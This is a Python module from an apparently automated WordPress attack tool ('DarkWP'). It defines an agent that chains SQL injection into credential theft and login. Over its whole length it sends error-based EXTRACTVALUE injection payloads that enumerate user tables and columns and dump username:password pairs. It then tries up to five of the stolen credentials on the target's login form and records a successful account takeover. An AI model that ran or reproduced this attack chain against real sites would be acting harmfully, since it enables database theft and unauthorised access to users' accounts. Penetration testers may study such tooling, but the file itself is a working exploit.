# agents/tier9.py — DarkWP otonomi: AttackChainEngine (SQLi -> cred -> login)
import sys, re
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


def _x(http, point, param, payload):
    try:
        r = dw.inject(http, point, param, payload)
        if r and r.text:
            m = re.search(r'~([^~]{1,200})~', r.text)
            if m: return m.group(1).strip()
    except Exception: pass
    return None


class AttackChainAgent(Agent):
    name = "AttackChainAgent"
    def followup(self, bus, http):
        if bus.data.get("_chain_done"): return
        bus.data["_chain_done"] = True
        if bus.data.get("authenticated"): return
        findings = [f for f in bus.findings if f.get("data_extracted")]
        if not findings: return
        bus.log("\n[A55] AttackChainAgent (SQLi -> cred -> login)")
        for f in findings[:3]:
            de = f.get("data_extracted") or {}
            tbls = (de.get("tables") or "").replace(" ", "")
            if not tbls: continue
            url = f.get("url")
            txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
            m = re.search(r'param[=:]\s*([A-Za-z0-9_\-\[\]]+)', txt)
            param = m.group(1) if m else None
            point = None
            for p in bus.points:
                if p.get("url") == url:
                    if param and param in (p.get("data") or {}): point = p; break
                    if not param and p.get("data"):
                        param = list(p["data"].keys())[0]; point = p; break
            if not point or not param: continue
            for tbl in [t for t in tbls.split(",") if t][:6]:
                if not any(k in tbl.lower() for k in ("user","admin","member","account","customer","login")): continue
                if bus.stopping(): break
                cols_s = _x(http, point, param,
                    "' AND EXTRACTVALUE(1,CONCAT(0x7e,SUBSTRING((SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='%s'),1,30),0x7e))-- " % tbl)
                if not cols_s: continue
                cols = [c.strip() for c in cols_s.split(",") if c.strip()]
                uc = next((c for c in cols if any(k in c.lower() for k in ("user","email","login","name"))), None)
                pc = next((c for c in cols if any(k in c.lower() for k in ("pass","pwd","hash","secret"))), None)
                if not uc or not pc: continue
                data_s = _x(http, point, param,
                    "' AND EXTRACTVALUE(1,CONCAT(0x7e,SUBSTRING((SELECT group_concat(CONCAT(%s,0x3a,%s) SEPARATOR 0x2c) FROM %s),1,30),0x7e))-- " % (uc, pc, tbl))
                if not data_s: continue
                creds = []
                for pair in data_s.split(","):
                    if ":" in pair:
                        u, pw = pair.split(":", 1)
                        creds.append((u.strip(), pw.strip()))
                if not creds: continue
                ev = "; ".join("%s:%s" % (u, pw) for u, pw in creds)[:400]
                bus.add_finding("Attack Chain: SQLi -> credential leak", "Critical", url,
                    detail="table=%s cols=%s/%s" % (tbl, uc, pc), evidence=ev,
                    exploited=True, confidence="kesin", how="EXTRACTVALUE dump",
                    category="Chain", verification=["error_based", "data_extraction"])
                for u, pw in creds[:5]:
                    try: bus.data["creds"].append({"source": "sqli", "raw": {"USER": u, "PASSWORD": pw}})
                    except Exception: pass
                if bus.login_forms:
                    try: auth_cls = dw.AuthAgent
                    except Exception: auth_cls = None
                    lf = bus.login_forms[0]
                    base = http.request(lf["url"]); blen = len(base.text) if base else 0
                    for u, pw in creds[:5]:
                        try:
                            if auth_cls and auth_cls()._try(bus, http, lf, u, pw, blen):
                                bus.data["authenticated"] = True
                                bus.add_finding("Attack Chain: SQLi -> Cred -> Login", "Critical", lf["url"],
                                    detail="%s:%s" % (u, pw), evidence="sqli dump + login basarili",
                                    exploited=True, confidence="kesin", how="AttackChainAgent",
                                    category="Chain", verification=["extraction", "auth_success"])
                                return
                        except Exception: pass
                return
